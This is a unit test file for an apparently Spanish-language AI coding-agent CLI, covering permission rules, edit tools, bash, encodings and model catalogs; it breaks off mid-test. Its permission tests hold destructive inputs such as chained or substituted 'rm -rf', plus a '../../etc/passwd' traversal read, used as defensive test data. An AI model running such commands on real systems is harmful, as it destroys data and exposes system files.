import assert from "node:assert/strict";
import { spawnSync } from "node:child_process";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { test } from "node:test";

// Antes de cargar nada, una carpeta de datos temporal para no tocar ~/.vipcode
const HOME = fs.mkdtempSync(path.join(os.tmpdir(), "vipcode-unit-"));
process.env.VIPCODE_HOME = HOME;
// Tampoco se leen las skills de ~/.claude ni de ~/.config/opencode de quien pasa las pruebas (en Windows la carpeta
// personal sale de USERPROFILE)
process.env.HOME = HOME;
process.env.USERPROFILE = HOME;

const tools = await import("../dist/tools.js");
const permissions = await import("../dist/permissions.js");
const { wildcardMatch } = await import("../dist/match.js");
const { parseFrontmatter } = await import("../dist/frontmatter.js");
const agents = await import("../dist/agents.js");
const commands = await import("../dist/commands.js");
const discovery = await import("../dist/discovery.js");
const config = await import("../dist/config.js");
const router = await import("../dist/router.js");
const editor = await import("../dist/tui/editor.js");
const { renderMarkdown } = await import("../dist/markdown.js");
const { CATALOG } = await import("../dist/catalog.js");
const auth = await import("../dist/auth.js");
const ranking = await import("../dist/ranking.js");
const skills = await import("../dist/skills.js");
const trust = await import("../dist/trust.js");
const trustinfo = await import("../dist/trustinfo.js");
const { evaluate } = await import("../dist/permissions.js");
const { showControl, stripControl, stripUnsafe } = await import("../dist/sanitize.js");
const textcalls = await import("../dist/textcalls.js");
const { RANKING_FIXTURE } = await import("./fixtures/ranking-data.mjs");

test("diff por líneas con contexto", () => {
  const old = Array.from({ length: 20 }, (_, i) => `linea ${i + 1}`).join("\n");
  const neu = old.replace("linea 5", "LINEA CINCO").replace("linea 15\n", "");
  const diff = tools.unifiedDiff(old, neu);
  assert.match(diff, /@@ línea 2 @@/);
  assert.match(diff, /- linea 5\n\+ LINEA CINCO/);
  assert.match(diff, /- linea 15/);
  assert.equal(tools.unifiedDiff("a\nb", "a\nb"), "(sin cambios)");
});

test("comodines", () => {
  assert.ok(wildcardMatch("gemini/*", "gemini/gemini-3.8-flash"));
  assert.ok(wildcardMatch("git status*", "git status --short"));
  assert.ok(!wildcardMatch("git status*", "git push"));
  assert.ok(wildcardMatch("a.b", "a.b"));
  assert.ok(!wildcardMatch("a.b", "axb"));
});

test("permisos: reglas, comandos encadenados y sustituciones", () => {
  const rules = { bash: { "*": "ask", "git status*": "allow", "rm *": "deny" }, edit: "allow", webfetch: "deny" };
  assert.equal(permissions.evaluate(rules, "bash", "git status"), "allow");
  assert.equal(permissions.evaluate(rules, "bash", "git status && rm -rf x"), "deny");
  assert.equal(permissions.evaluate(rules, "bash", "git status | less"), "ask");
  assert.equal(permissions.evaluate(rules, "bash", "git status $(rm -rf x)"), "ask");
  assert.equal(permissions.evaluate(rules, "write", "a.txt"), "allow");
  assert.equal(permissions.evaluate(rules, "web", "https://x"), "deny");
  assert.equal(permissions.evaluate({}, "mcp", "github_create"), "ask");
  assert.equal(permissions.evaluate({ mcp: { "github_*": "allow" } }, "mcp", "github_list"), "allow");
  assert.equal(permissions.suggestPattern("npm test -- --watch"), "npm test*");
  assert.equal(permissions.suggestPattern("ls -la"), "ls*");

  const grants = new permissions.SessionGrants();
  grants.allowPattern("bash", "npm test*");
  assert.ok(grants.allows("bash", "npm test"));
  assert.ok(!grants.allows("bash", "npm test && rm -rf /"));
  grants.allowKind("write");
  assert.ok(grants.allows("write", "x"));
});

test("permisos: createAsker respeta deny y allow antes de preguntar", async () => {
  let asked = 0;
  const ask = permissions.createAsker(
    () => ({ bash: { "*": "ask", "rm*": "deny", "ls*": "allow" } }),
    new permissions.SessionGrants(),
    async () => {
      asked++;
      return { allow: true };
    },
  );
  assert.deepEqual((await ask({ kind: "bash", title: "", preview: "", subject: "rm -rf x" })).allow, false);
  assert.equal((await ask({ kind: "bash", title: "", preview: "", subject: "ls" })).allow, true);
  assert.equal(asked, 0);
  assert.equal((await ask({ kind: "bash", title: "", preview: "", subject: "npm i" })).allow, true);
  assert.equal(asked, 1);
});

test("frontmatter y agentes en .md", () => {
  const { data, body } = parseFrontmatter("---\ndescription: Revisor\nmode: subagent\ntools:\n  write: false\n  bash: false\n---\nRevisa con cuidado.\n");
  assert.equal(data.description, "Revisor");
  assert.equal(body.trim(), "Revisa con cuidado.");

  const root = fs.mkdtempSync(path.join(os.tmpdir(), "vipcode-agents-"));
  fs.mkdirSync(path.join(root, ".vipcode", "agents"), { recursive: true });
  fs.writeFileSync(path.join(root, ".vipcode", "agents", "revisor.md"), "---\ndescription: Revisor\nmode: subagent\ntools:\n  write: false\n  edit: false\n---\nRevisa.");
  fs.mkdirSync(path.join(root, ".opencode", "agent"), { recursive: true });
  fs.writeFileSync(path.join(root, ".opencode", "agent", "docs.md"), "---\ndescription: Escribe documentación\nmode: primary\n---\nEscribe docs.");
  const list = agents.loadAgents(root, { ...config.DEFAULT_CONFIG, agents: { plan: { model: "groq/*" } } });
  const revisor = list.find((a) => a.name === "revisor");
  assert.ok(revisor);
  assert.equal(revisor.mode, "subagent");
  assert.equal(agents.toolEnabled(revisor, "write_file"), false);
  assert.equal(agents.toolEnabled(revisor, "edit_file"), false);
  assert.equal(agents.toolEnabled(revisor, "multi_edit"), false);
  assert.equal(agents.toolEnabled(revisor, "read_file"), true);
  assert.ok(list.find((a) => a.name === "docs" && a.mode === "primary"));
  // "plan" en el config es el agente planear (se llamaba así antes)
  assert.equal(list.find((a) => a.name === "planear").model, "groq/*");
  assert.deepEqual(
    agents.primaryAgents(list).map((a) => a.name),
    ["programar", "planear", "profe", "docs"],
  );
  fs.rmSync(root, { recursive: true, force: true });
});

test("comandos con plantilla: $ARGUMENTS, $1 y !`comando`", async () => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "vipcode-cmd-"));
  fs.mkdirSync(path.join(root, ".vipcode", "commands"), { recursive: true });
  fs.writeFileSync(path.join(root, ".vipcode", "commands", "saluda.md"), "---\ndescription: Saluda\nagent: plan\n---\nSaluda a $1 ($ARGUMENTS). Hoy: !`echo martes`");
  const list = commands.loadCommands(root, config.DEFAULT_CONFIG);
  const saluda = list.find((c) => c.name === "saluda");
  assert.equal(saluda.agent, "plan");
  // En una carpeta en la que no confías, las !`órdenes` de sus comandos no se ejecutan
  let text = await commands.expandCommand(saluda, '"Ana López" y $& más', root);
  assert.equal(text, 'Saluda a Ana López ("Ana López" y $& más). Hoy: (no ejecutado: esta carpeta no es de confianza; usa «vipcode trust»)');
  trust.trustProject(root);
  const trusted = commands.loadCommands(root, config.DEFAULT_CONFIG).find((c) => c.name === "saluda");
  text = await commands.expandCommand(trusted, '"Ana López" y $& más', root);
  assert.equal(text, 'Saluda a Ana López ("Ana López" y $& más). Hoy: martes');
  assert.ok(list.find((c) => c.name === "init"));
  fs.rmSync(root, { recursive: true, force: true });
});

test("edit_file: exacto, aproximado (sangría) y protección de leer antes", async () => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "vipcode-edit-"));
  const file = path.join(root, "a.js");
  fs.writeFileSync(file, "function f() {\n    return 1;\n}\n");
  const readTimes = new Map();
  const ctx = { root, bashTimeoutMs: 1000, readTimes, ask: async () => ({ allow: true }) };
  const list = tools.CORE_TOOLS;

  let result = await tools.runTool(list, "edit_file", JSON.stringify({ path: "a.js", old_string: "return 1;", new_string: "return 2;" }), ctx, false);
  assert.ok(result.isError);
  assert.match(result.output, /lee a\.js con read_file/);

  // 3 líneas: el salto de línea del final no cuenta como una cuarta vacía
  const lines = await tools.runTool(list, "read_file", JSON.stringify({ path: "a.js" }), ctx, false);
  assert.equal(lines.output, "1\tfunction f() {\n2\t    return 1;\n3\t}");
  result = await tools.runTool(list, "edit_file", JSON.stringify({ path: "a.js", old_string: "return 1;", new_string: "return 2;" }), ctx, false);
  assert.ok(!result.isError, result.output);
  assert.match(result.display, /- {5}return 1;\n\+ {5}return 2;/);

  // Sin la sangría: la encuentra igual y se la devuelve
  result = await tools.runTool(list, "edit_file", JSON.stringify({ path: "a.js", old_string: "function f() {\nreturn 2;\n}", new_string: "function f() {\nreturn 3;\n}" }), ctx, false);
  assert.ok(!result.isError, result.output);
  assert.match(result.output, /aproximada/);
  assert.equal(fs.readFileSync(file, "utf8"), "function f() {\n    return 3;\n}\n");

  // Si alguien cambia el fichero por fuera, hay que volver a leerlo
  await new Promise((r) => setTimeout(r, 20));
  fs.writeFileSync(file, "otro contenido\n");
  result = await tools.runTool(list, "edit_file", JSON.stringify({ path: "a.js", old_string: "otro", new_string: "x" }), ctx, false);
  assert.match(result.output, /ha cambiado desde que lo leíste/);

  // Fuera del proyecto no se puede
  result = await tools.runTool(list, "read_file", JSON.stringify({ path: "../../etc/passwd" }), ctx, false);
  assert.match(result.output, /fuera del proyecto/);

  // En modo solo lectura no se puede escribir
  result = await tools.runTool(list, "write_file", JSON.stringify({ path: "b.txt", content: "x" }), ctx, true);
  assert.match(result.output, /solo lectura/);

  // Si falta un argumento obligatorio se le dice cuál (y new_string vacío sí vale: es borrar texto)
  result = await tools.runTool(list, "edit_file", JSON.stringify({ old_string: "a", new_string: "b" }), ctx, false);
  assert.match(result.output, /le faltan argumentos obligatorios: path/);
  result = await tools.runTool(list, "edit_file", JSON.stringify({ path: "", old_string: "a" }), ctx, false);
  assert.match(result.output, /le faltan argumentos obligatorios: path, new_string/);
  fs.rmSync(root, { recursive: true, force: true });
});

test("multi_edit: varios cambios en orden, una sola pregunta y todos o ninguno", async () => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "vipcode-multi-"));
  const file = path.join(root, "a.js");
  const original = "const a = 1;\nconst b = 2;\nlog(a);\nlog(a);\n";
  fs.writeFileSync(file, original);
  const asks = [];
  let allow = true;
  const ctx = { root, bashTimeoutMs: 1000, readTimes: new Map(), ask: async (request) => (asks.push(request), { allow }) };
  const list = tools.CORE_TOOLS;
  const multi = list.find((tool) => tool.name === "multi_edit");
  // Escribe como edit_file: los agentes de solo lectura no la tienen y pide permiso de escritura
  assert.equal(multi.readOnly, false);
  assert.equal(multi.permission, "write");
  const run = (args, readOnly = false) => tools.runTool(list, "multi_edit", JSON.stringify({ path: "a.js", ...args }), ctx, readOnly);

  let result = await run({ edits: [{ old_string: "= 1", new_string: "= 10" }] }, true);
  assert.match(result.output, /solo lectura/);
  // Hay que haberlo leído antes, como con edit_file
  result = await run({ edits: [{ old_string: "= 1", new_string: "= 10" }] });
  assert.ok(result.isError);
  assert.match(result.output, /lee a\.js con read_file/);
  await tools.runTool(list, "read_file", JSON.stringify({ path: "a.js" }), ctx, false);

  // El segundo no encuentra su texto: no se escribe nada, no se pregunta, y se dice cuál ha fallado
  result = await run({ edits: [{ old_string: "= 1", new_string: "= 10" }, { old_string: "const zz = 9;", new_string: "x" }, { old_string: "= 2", new_string: "= 20" }] });
  assert.ok(result.isError);
  assert.match(result.output, /^Error en el cambio 2 de 3: old_string no aparece/);
  assert.match(result.output, /No se ha cambiado nada/);
  assert.equal(fs.readFileSync(file, "utf8"), original);
  assert.equal(asks.length, 0);
  // Ambiguo: también falla entero
  result = await run({ edits: [{ old_string: "= 2", new_string: "= 20" }, { old_string: "log(a);", new_string: "log(b);" }] });
  assert.match(result.output, /^Error en el cambio 2 de 2: old_string aparece 2 veces/);
  assert.equal(fs.readFileSync(file, "utf8"), original);

  // Si dices que no, tampoco
  allow = false;
  result = await run({ edits: [{ old_string: "= 2", new_string: "= 20" }] });
  assert.match(result.output, /rechazado la edición/);
  assert.equal(fs.readFileSync(file, "utf8"), original);
  asks.length = 0;
  allow = true;

  // Cada cambio va sobre el resultado del anterior (el segundo busca lo que ha puesto el primero) y replace_all vale.
  // La lista puede llegar como texto JSON (los modelos flojos la mandan así)
  const written = tools.beginTurn();
  const edits = [
    { old_string: "const a = 1;", new_string: "const total = 1;" },
    { old_string: "const total = 1;", new_string: "const total = 100;" },
    { old_string: "log(a);", new_string: "log(total);", replace_all: true },
  ];
  result = await run({ edits: JSON.stringify(edits) });
  assert.ok(!result.isError, result.output);
  assert.equal(fs.readFileSync(file, "utf8"), "const total = 100;\nconst b = 2;\nlog(total);\nlog(total);\n");
  assert.match(result.output, /3 cambios, 4 sustitución\/es/);
  // Una sola pregunta con el diff de todo junto
  assert.equal(asks.length, 1);
  assert.equal(asks[0].kind, "write");
  assert.equal(asks[0].subject, "a.js");
  assert.match(asks[0].preview, /- const a = 1;\n\+ const total = 100;[\s\S]*\+ log\(total\);/);
  assert.deepEqual(result.stats, { added: 3, removed: 3 });
  assert.equal(tools.describeCall("multi_edit", JSON.stringify({ path: "a.js", edits })), "a.js (3 cambios)");
  // /undo sin git lo deja como estaba
  assert.deepEqual(tools.undoEdits(root, written).files, ["a.js"]);
  assert.equal(fs.readFileSync(file, "utf8"), original);

  // Lo que ya está hecho: si todo queda igual no se escribe; si uno parece ya hecho, se dice cuál y no se escribe nada
  await tools.runTool(list, "read_file", JSON.stringify({ path: "a.js" }), ctx, false);
  asks.length = 0;
  result = await run({ edits: [{ old_string: "const b = 2;", new_string: "const b = 2;" }] });
  assert.ok(!result.isError);
  assert.match(result.output, /^Nada que cambiar/);
  result = await run({ edits: [{ old_string: "= 1", new_string: "= 5" }, { old_string: "const b = 1;", new_string: "const b = 2;" }] });
  assert.ok(result.isError);
  assert.match(result.output, /^Error en el cambio 2 de 2: parece ya hecho[^\n]*línea 2 \(contando los cambios anteriores/);
  assert.equal(fs.readFileSync(file, "utf8"), original);
  assert.equal(asks.length, 0);

  // Lista vacía o que no es lista
  result = await run({ edits: [] });
  assert.match(result.output, /al menos un cambio/);
  result = await run({ edits: "nada" });
  assert.match(result.output, /al menos un cambio/);
  fs.rmSync(root, { recursive: true, force: true });
});

test("multi_edit: respeta Windows-1252, los CRLF y el BOM del fichero", async () => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "vipcode-multi-enc-"));
  const ctx = { root, bashTimeoutMs: 1000, readTimes: new Map(), ask: async () => ({ allow: true }) };
  const list = tools.CORE_TOOLS;
  // «año» y «€» en Windows-1252, con saltos de Windows
  fs.writeFileSync(path.join(root, "viejo.txt"), Buffer.from([0x61, 0xf1, 0x6f, 0x0d, 0x0a, 0x80, 0x31, 0x0d, 0x0a]));
  // UTF-8 con BOM y CRLF
  fs.writeFileSync(path.join(root, "bom.cs"), "﻿class A {\r\n  int x = 1;\r\n  int y = 2;\r\n}\r\n");
  for (const name of ["viejo.txt", "bom.cs"]) {
    await tools.runTool(list, "read_file", JSON.stringify({ path: name }), ctx, false);
  }
  let result = await tools.runTool(list, "multi_edit", JSON.stringify({ path: "viejo.txt", edits: [{ old_string: "año", new_string: "niño" }, { old_string: "€1", new_string: "€2" }] }), ctx, false);
  assert.ok(!result.isError, result.output);
  assert.deepEqual([...fs.readFileSync(path.join(root, "viejo.txt"))], [0x6e, 0x69, 0xf1, 0x6f, 0x0d, 0x0a, 0x80, 0x32, 0x0d, 0x0a]);
  // Lo que no existe en Windows-1252 no se escribe (y no se escribe nada)
  result = await tools.runTool(list, "multi_edit", JSON.stringify({ path: "viejo.txt", edits: [{ old_string: "€2", new_string: "€3" }, { old_string: "niño", new_string: "niño ✓" }] }), ctx, false);
  assert.ok(result.isError);
  assert.match(result.output, /Windows-1252/);
  assert.deepEqual([...fs.readFileSync(path.join(root, "viejo.txt"))], [0x6e, 0x69, 0xf1, 0x6f, 0x0d, 0x0a, 0x80, 0x32, 0x0d, 0x0a]);

  result = await tools.runTool(list, "multi_edit", JSON.stringify({ path: "bom.cs", edits: [{ old_string: "int x = 1;\n  int y = 2;", new_string: "int x = 10;\n  int y = 20;" }, { old_string: "class A", new_string: "class B" }] }), ctx, false);
  assert.ok(!result.isError, result.output);
  assert.equal(fs.readFileSync(path.join(root, "bom.cs"), "utf8"), "﻿class B {\r\n  int x = 10;\r\n  int y = 20;\r\n}\r\n");
  fs.rmSync(root, { recursive: true, force: true });
});

test("multi_edit: rutas fuera del proyecto y ficheros con secretos, como edit_file", async () => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "vipcode-multi-sec-"));
  fs.writeFileSync(path.join(root, ".env"), "CLAVE=inventada\n");
  const asks = [];
  const ctx = { root, bashTimeoutMs: 1000, readTimes: new Map(), ask: async (request) => (asks.push(request), { allow: true }) };
  const list = tools.CORE_TOOLS;
  let result = await tools.runTool(list, "multi_edit", JSON.stringify({ path: "../fuera.txt", edits: [{ old_string: "a", new_string: "b" }] }), ctx, false);
  assert.match(result.output, /fuera del proyecto/);
  // Un fichero con secretos no se enseña en el error: hay que leerlo con read_file (que pregunta)
  result = await tools.runTool(list, "multi_edit", JSON.stringify({ path: ".env", edits: [{ old_string: "inventada", new_string: "otra" }] }), ctx, false);
  assert.ok(result.isError);
  assert.doesNotMatch(result.output, /inventada/);
  assert.equal(asks.length, 0);
  assert.equal(fs.readFileSync(path.join(root, ".env"), "utf8"), "CLAVE=inventada\n");
  fs.rmSync(root, { recursive: true, force: true });
});

test("multi_edit sigue las reglas de edit_file de cada agente", () => {
  const agent = (tools) => ({ name: "x", tools });
  assert.equal(agents.toolEnabled(agent({}), "multi_edit"), true);
  assert.equal(agents.toolEnabled(agent({ edit_file: false }), "multi_edit"), false);
  assert.equal(agents.toolEnabled(agent({ multi_edit: false }), "multi_edit"), false);
  assert.equal(agents.toolEnabled(agent({ multi_edit: false }), "edit_file"), true);
  assert.equal(agents.toolEnabled(agent({ "*": false, edit_file: true }), "multi_edit"), true);
  assert.equal(agents.toolEnabled(agent({ edit_file: false, multi_edit: true }), "multi_edit"), true);
});

test("grep, glob, todowrite y menciones @", async () => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "vipcode-grep-"));
  fs.mkdirSync(path.join(root, "src"));
  fs.writeFileSync(path.join(root, "src", "uno.ts"), "export const hola = 1;\n");
  fs.writeFileSync(path.join(root, "src", "dos.ts"), "const adios = 2;\n");
  const ctx = { root, bashTimeoutMs: 5000, readTimes: new Map(), ask: async () => ({ allow: true }) };
  const grep = await tools.runTool(tools.CORE_TOOLS, "grep", JSON.stringify({ pattern: "hola" }), ctx, false);
  assert.match(grep.output, /src\/uno\.ts:1: export const hola/);
  const glob = await tools.runTool(tools.CORE_TOOLS, "glob", JSON.stringify({ pattern: "**/*.ts" }), ctx, false);
  assert.equal(glob.output, "src/dos.ts\nsrc/uno.ts");

  let todos = [];
  const todoCtx = { ...ctx, todos: { get: () => todos, set: (list) => (todos = list) } };
  await tools.runTool(tools.CORE_TOOLS, "todowrite", JSON.stringify({ todos: [{ content: "uno", status: "in_progress" }, { content: "dos", status: "raro" }] }), todoCtx, false);
  assert.deepEqual(todos, [
    { content: "uno", status: "in_progress" },
    { content: "dos", status: "pending" },
  ]);

  const mentions = tools.expandMentions("mira @src/uno.ts.", root, ctx.readTimes);
  assert.deepEqual(mentions.files, ["src/uno.ts"]);
  assert.match(mentions.text, /<fichero ruta="src\/uno.ts">\n1\texport const hola/);
  assert.ok(ctx.readTimes.has(path.join(root, "src", "uno.ts")));
  // La lista de ficheros para @ se recorre en segundo plano: la primera vez se empieza y luego ya está
  tools.suggestFiles(root, "uno");
  await (await import("../dist/filelist.js")).scanFiles(root);
  assert.deepEqual(tools.suggestFiles(root, "uno"), ["src/uno.ts"]);
  fs.rmSync(root, { recursive: true, force: true });
});

test("bash: salida, código y tiempo límite", async () => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "vipcode-bash-"));
  const ctx = { root, bashTimeoutMs: 5000, readTimes: new Map(), ask: async () => ({ allow: true }) };
  let result = await tools.runTool(tools.CORE_TOOLS, "bash", JSON.stringify({ command: "echo hola; exit 3" }), ctx, false);
  assert.equal(result.output, "Código de salida: 3\nhola");
  result = await tools.runTool(tools.CORE_TOOLS, "bash", JSON.stringify({ command: "sleep 5", timeout_ms: 300 }), ctx, false);
  assert.match(result.output, /Cortado por tiempo tras 0\.3 s/);
  const denied = { ...ctx, ask: async () => ({ allow: false, feedback: "usa npm" }) };
  result = await tools.runTool(tools.CORE_TOOLS, "bash", JSON.stringify({ command: "yarn" }), denied, false);
  assert.match(result.output, /rechazado.*Motivo: usa npm/);
  // Cortar por tiempo ya no espera al proceso: en Windows puede tener la carpeta abierta un momento más (a uno recién lanzado
  // se le para pasado 1,5 s). Se borra sin bloquear, para que mientras tanto vipcode pueda pararlo
  await fs.promises.rm(root, { recursive: true, force: true, maxRetries: 50, retryDelay: 100 });
});

test("HTML a texto y resultados de búsqueda", () => {
  assert.equal(tools.htmlToText("<h1>Hola</h1><p>adi&oacute;s &amp; <b>más</b></p><script>x()</script>"), "# Hola\n\nadiós & más");
  const html = `<a rel="nofollow" class="result__a" href="//duckduckgo.com/l/?uddg=https%3A%2F%2Fnodejs.org%2Fapi%2Ffs.html&rut=x">File <b>system</b></a>
  <a class="result__snippet" href="x">The <b>fs</b> module</a>
  <a class="result__a" href="https://example.com">Example</a>`;
  const results = tools.parseSearchResults(html, 5);
  assert.deepEqual(results[0], { title: "File system", url: "https://nodejs.org/api/fs.html", snippet: "The fs module" });
  assert.equal(results[1].url, "https://example.com");
});

test("descubrimiento: formatos de OpenRouter, Groq, Mistral y Gemini", () => {
  const openrouter = CATALOG.find((p) => p.name === "openrouter");
  const models = discovery.parseModels(
    {
      data: [
        { id: "a/b:free", context_length: 50000, supported_parameters: ["tools"], architecture: { input_modalities: ["text", "image"] } },
        { id: "a/c:free", context_length: 50000, supported_parameters: [] },
        { id: "a/pago", context_length: 50000, supported_parameters: ["tools"], pricing: { prompt: "0.1", completion: "0.2" } },
        { id: "a/gratis", context_length: 9000, supported_parameters: ["tools"], pricing: { prompt: "0", completion: "0" } },
        { id: "openrouter/auto", supported_parameters: ["tools"], pricing: { prompt: "-1", completion: "-1" } },
      ],
    },
    openrouter,
  );
  assert.deepEqual(models, [
    { id: "a/b:free", context: 50000, vision: true },
    { id: "a/gratis", context: 9000, vision: false },
  ]);

  const groq = CATALOG.find((p) => p.name === "groq");
  const groqModels = discovery.parseModels({ data: [{ id: "nuevo", context_window: 131072 }, { id: "viejo", active: false }, { id: "whisper-large-v3" }] }, groq);
  assert.deepEqual(groqModels, [{ id: "nuevo", context: 11000, vision: false }]);

  const mistral = CATALOG.find((p) => p.name === "mistral");
  const mistralModels = discovery.parseModels(
    {
      data: [
        { id: "m1", max_context_length: 32000, capabilities: { function_calling: true, vision: true } },
        { id: "m2", capabilities: { function_calling: false } },
        { id: "mistral-embed", capabilities: { function_calling: true } },
      ],
    },
    mistral,
  );
  assert.deepEqual(mistralModels, [{ id: "m1", context: 32000, vision: true }]);

  const gemini = CATALOG.find((p) => p.name === "gemini");
  const geminiModels = discovery.parseModels({ data: [{ id: "models/gemini-9-flash" }, { id: "models/gemini-9-flash-image" }, { id: "models/text-embedding" }] }, gemini);
  assert.deepEqual(geminiModels, [{ id: "gemini-9-flash", context: 250000, vision: false }]);
  // Los Gemini 2.x ya no son para claves nuevas («no disponible»): ni en el catálogo ni al descubrir modelos, ni aunque
  // estuvieran en los descubiertos con una versión anterior de vipcode
  assert.ok(!gemini.models.some((model) => model.id.startsWith("gemini-2.")));
  assert.deepEqual(discovery.parseModels({ data: [{ id: "models/gemini-2.5-pro" }, { id: "models/gemini-2.5-flash" }, { id: "models/gemini-3.9-flash" }] }, gemini).map((model) => model.id), ["gemini-3.9-flash"]);
  // De Gemini solo los del plan gratis: su lista trae también de pago, preview y de imágenes, que contestan «no incluido»
  const paid = ["gemini-pro-latest", "gemini-3-flash-preview", "gemini-3.1-pro-preview", "gemini-3.1-pro-preview-customtools", "gemini-3.1-flash-lite-preview", "gemini-nano-banana-2.1", "gemini-omni-flash-preview", "gemini-omni-1.1-flash", "gemini-4-argon", "gemini-3.8-flash-tts", "gemini-3.8-live"];
  const free = ["gemini-3.8-flash", "gemini-3.5-flash-lite", "gemini-flash-latest", "gemini-flash-lite-latest", "gemini-4-flash", "gemma-4-31b-it"];
  assert.deepEqual(discovery.parseModels({ data: [...paid, ...free].map((id) => ({ id: `models/${id}` })) }, gemini).map((model) => model.id), free);
  assert.ok(gemini.models.every((model) => new RegExp(gemini.modelFilter, "i").test(model.id)));
  fs.writeFileSync(path.join(HOME, "models.json"), JSON.stringify({ updated: Date.now(), providers: { gemini: { updated: Date.now(), models: [{ id: "gemini-2.5-pro", context: 250000 }, { id: "gemini-3.9-flash", context: 250000 }] } } }));
  const cached = discovery.buildProviders({ ...config.DEFAULT_CONFIG, enabledProviders: ["gemini"] })[0].models.map((model) => model.id);
  fs.rmSync(path.join(HOME, "models.json"));
  assert.ok(cached.includes("gemini-3.9-flash") && !cached.includes("gemini-2.5-pro"), cached.join(", "));
  // ModelScope cambia de modelos a menudo: se descubren solos, pero solo los de las familias buenas para programar
  const modelscope = CATALOG.find((p) => p.name === "modelscope");
  const listed = ["Qwen/Qwen3.8-27B", "Qwen/Qwen-Image-Edit", "deepseek-ai/DeepSeek-V4.1-Flash", "ZhipuAI/GLM-5.2", "MiniMax/MiniMax-M3", "opencompass/CompassJudger-1-32B-Instruct", "XGenerationLab/XiYanSQL-QwenCoder-32B-2504", "MedAIBase/AntAngelMed", "PaddlePaddle/ERNIE-4.5-0.3B-PT"];
  assert.deepEqual(
    discovery.parseModels({ data: listed.map((id) => ({ id })) }, modelscope).map((model) => model.id),
    ["Qwen/Qwen3.8-27B", "deepseek-ai/DeepSeek-V4.1-Flash", "ZhipuAI/GLM-5.2", "MiniMax/MiniMax-M3"],
  );
  assert.ok(modelscope.pruneMissing && modelscope.models.every((model) => discovery.parseModels({ data: [{ id: model.id }] }, modelscope).length === 1));
  // Los Flash piensan en nivel bajo (con el de serie tardan tanto en empezar que parece que no contestan), y a Gemini se le
  // espera más que al resto; los Flash-Lite y Gemma, con lo de serie
  assert.equal(gemini.models.find((model) => model.id === "gemini-3.8-flash").reasoningEffort, "low");
  assert.equal(gemini.models.find((model) => model.id === "gemini-3.5-flash").reasoningEffort, "low");
  assert.equal(gemini.firstResponseMs, 60000);
  assert.equal(gemini.models.find((model) => model.id === "gemini-3.5-flash-lite").reasoningEffort, undefined);
  assert.equal(gemini.models.find((model) => model.id.startsWith("gemma-")).reasoningEffort, undefined);

  // OVHcloud lista también modelos de vectores, voz e imágenes (sin max_completion_tokens)
  const ovh = CATALOG.find((p) => p.name === "ovhcloud");
  const ovhModels = discovery.parseModels(
    {
      data: [
        { id: "Qwen9-27B", context_length: 262144, max_completion_tokens: 262144 },
        { id: "bge-m3", context_length: 8192, max_completion_tokens: 0 },
        { id: "vectores-nuevos", context_length: 8192, max_completion_tokens: 0 },
      ],
    },
    ovh,
  );
  assert.deepEqual(ovhModels, [{ id: "Qwen9-27B", context: 262144, vision: false }]);

  // LLM7: solo los gratis (no "pro"), de chat y con herramientas
  const llm7 = CATALOG.find((p) => p.name === "llm7");
  const llm7Models = discovery.parseModels(
    {
      data: [
        { id: "gratis-turbo", model_type: "chat", tier: "turbo", context_window: { tokens: 200000 }, capabilities: { tools: true, vision: false } },
        { id: "de-pago", model_type: "chat", tier: "pro", usage_based_only: true, capabilities: { tools: true } },
        { id: "sin-herramientas", model_type: "chat", tier: "turbo", tools_calling: false, capabilities: { tools: false } },
        { id: "dibujos", model_type: "image", tier: "turbo", capabilities: { tools: true } },
      ],
    },
    llm7,
  );
  assert.deepEqual(llm7Models, [{ id: "gratis-turbo", context: 200000, vision: false }]);
});

test("catálogo: sin los modelos que han desaparecido y ningún proveedor vacío", () => {
  // Los que ya no estaban en la lista de modelos de su proveedor (vigilancia del 16 de diciembre de 2026): con ellos,
  // vipcode perdía un intento cada vez antes de pasar al siguiente
  const gone = {
    nvidia: ["deepseek-ai/deepseek-v4.1-flash", "google/gemma-4-31b-it", "meta/muse-glimmer-30b", "openai/gpt-oss-20b"],
    openrouter: ["thinkingmachines/inkling:free", "poolside/laguna-s-2.1:free", "cohere/north-mini-code:free", "dots-studio/dots-3-note-preview:free", "thinkingmachines/inkling-small:free", "xingchen-agi/xing4.0-29b-a4b:free", "recursive/flint-v1.0:free", "poolside/laguna-xs-2.1:free"],
    sambanova: ["DeepSeek-V3.1", "Meta-Llama-3.3-70B-Instruct", "DeepSeek-V3.2"],
    vercel: ["reflection/beam-free"],
    unorouter: ["gemma-4-31b-it:free", "minimax-m2.7:free"],
    kilo: ["reflection/beam-free", "poolside/laguna-s-2.1:free", "cohere/north-mini-code:free", "recursive/flint-v1.0:free", "dots-studio/dots-3-note-preview:free", "xingchen-agi/xing4.0-29b-a4b:free"],
    llm7: ["codestral-latest", "nemotron-3-nano:30b"],
  };
  for (const [name, ids] of Object.entries(gone)) {
    const provider = CATALOG.find((p) => p.name === name);
    const left = provider.models.map((model) => model.id);
    assert.deepEqual(left.filter((id) => ids.includes(id)), [], name);
  }
  // Los locales (Ollama, LM Studio…) no traen modelos: se buscan en tu ordenador
  for (const provider of CATALOG.filter((p) => !p.local)) {
    assert.ok(provider.models.length > 0, provider.name);
  }
  // Sus sucesores, gratis y con herramientas
  assert.ok(CATALOG.find((p) => p.name === "openrouter").models.some((model) => model.id === "recursive/flint-v1.1:free"));
  assert.ok(CATALOG.find((p) => p.name === "kilo").models.some((model) => model.id === "recursive/flint-v1.1:free"));
  // Beam Contributor (Reflection puede entrenar con lo que le mandas) y Ling 3.1 Flash (de pago: gasta el crédito) no están
  const vercel = CATALOG.find((p) => p.name === "vercel").models.map((model) => model.id);
  assert.ok(!vercel.includes("reflection/beam-contributor") && !vercel.includes("inclusionai/ling-3.1-flash-1019"));
});

test("proveedores: los tuyos primero, fusión por nombre, retirados y filtros", () => {
  const cfg = {
    ...config.DEFAULT_CONFIG,
    providers: [
      { name: "mio", baseURL: "http://x/v1", apiKey: "k", models: [{ id: "m", context: 1000 }] },
      { name: "groq", models: [{ id: "openai/gpt-oss-120b", context: 5000 }, { id: "extra", context: 4000 }] },
